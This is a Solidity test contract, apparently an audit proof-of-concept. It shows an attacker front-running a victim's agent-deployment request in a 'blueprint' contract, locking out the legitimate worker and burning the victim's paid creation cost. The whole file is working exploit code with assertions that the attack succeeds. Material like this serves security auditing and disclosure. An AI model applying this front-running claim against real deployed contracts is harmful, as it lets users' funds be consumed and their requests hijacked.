// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L14_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xCAFE);
    address internal constant ATTACKER = address(0xB0B);
    address internal constant USER1 = address(0x1234);

    uint256 internal constant COST = 100e18;
    uint256 internal constant TOPUP = 1e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _configurePayment();

        mockToken.mint(VICTIM, 1000e18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");

        _createAndClaimFirst(p1);

        uint256 initialBal = mockToken.balanceOf(VICTIM);

        vm.prank(VICTIM);
        bytes32 req2 = blueprint.createAgentWithToken(
            p2, "proposal-2", address(0), "server-2", address(mockToken)
        );
        assertEq(mockToken.balanceOf(VICTIM), initialBal - COST, "victim paid create cost");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, req2);

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, req2)
        );
        assertFalse(okAfter, "legitimate worker blocked after attacker claim");

        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), TOPUP);

        assertEq(
            blueprint.userTopUpMp(VICTIM, address(mockToken)),
            TOPUP,
            "create cost was not credited as refund"
        );
        assertEq(
            mockToken.balanceOf(VICTIM),
            initialBal - COST - TOPUP,
            "create cost irreversibly consumed"
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, ATTACKER, "attacker owns stuck request");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createAndClaimFirst(bytes32 p1) private {
        vm.prank(USER1);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(p1, "proposal-1", "server-1");

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, req1)
        );
        assertTrue(okBefore, "legitimate worker claim before attack");
    }
}
